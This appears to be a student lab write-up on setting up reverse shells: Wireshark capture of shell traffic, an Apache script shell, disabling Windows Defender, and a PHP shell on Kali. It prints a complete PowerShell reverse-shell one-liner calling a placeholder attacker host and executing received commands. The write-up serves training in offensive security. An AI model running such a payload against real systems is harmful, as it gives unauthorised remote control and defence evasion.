## Roadmap
In this lab exercise, we delved into setting up reverse shells to gain access to remote systems by exploiting port 4449. The goal was to understand how reverse shells operate and the steps involved in bypassing system defenses to establish command and control channels.

## Lab Notes
### Initial Packet Analysis
We started with Wireshark, analyzing packets related to reverse shell activity. Using cyber.local credentials, we captured and followed TCP streams to observe how commands are transmitted across the connection. This process revealed how data from our reverse shell commands appeared in captured packets.

![Screenshot 2024-10-30 094232](https://github.com/user-attachments/assets/49b33dcf-b041-43b7-b332-0b7ac250e85e)

### Apache Server Reverse Shell
The next step involved interacting with an Apache server. We pushed a script onto the server and executed it to establish a shell. The screenshot below demonstrates the script and its execution.

![Screenshot 2024-10-30 095341](https://github.com/user-attachments/assets/8b4e5a6d-e13d-4280-8e98-3dff8f076fd1)

### Windows Reverse Shell Setup
Moving on to Windows, we needed to disable Windows Defender to bypass security measures. After running two PowerShell commands to turn off Defender, we utilized a PowerShell script on our Kali system to set up a listener and gain access to the Windows machine.

![Screenshot 2024-10-30 101735](https://github.com/user-attachments/assets/1338d34e-8154-48a9-9ded-63cb9e3d58e2)

The script was the following code:

`powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

### PHP Reverse Shell on Kali
For our Linux systems, we used a simple PHP script to set up another reverse shell. This lightweight approach required minimal configuration, and it provided quick access back to our Kali box.

<img width="942" alt="Capture" src="https://github.com/user-attachments/assets/24a481fb-5a14-4831-b5f0-b1ed61a89357">

## Troubleshooting
**Windows Defender:** Disabling Defender required administrative privileges and the correct PowerShell commands, which was a critical step to allow the reverse shell script to run uninterrupted.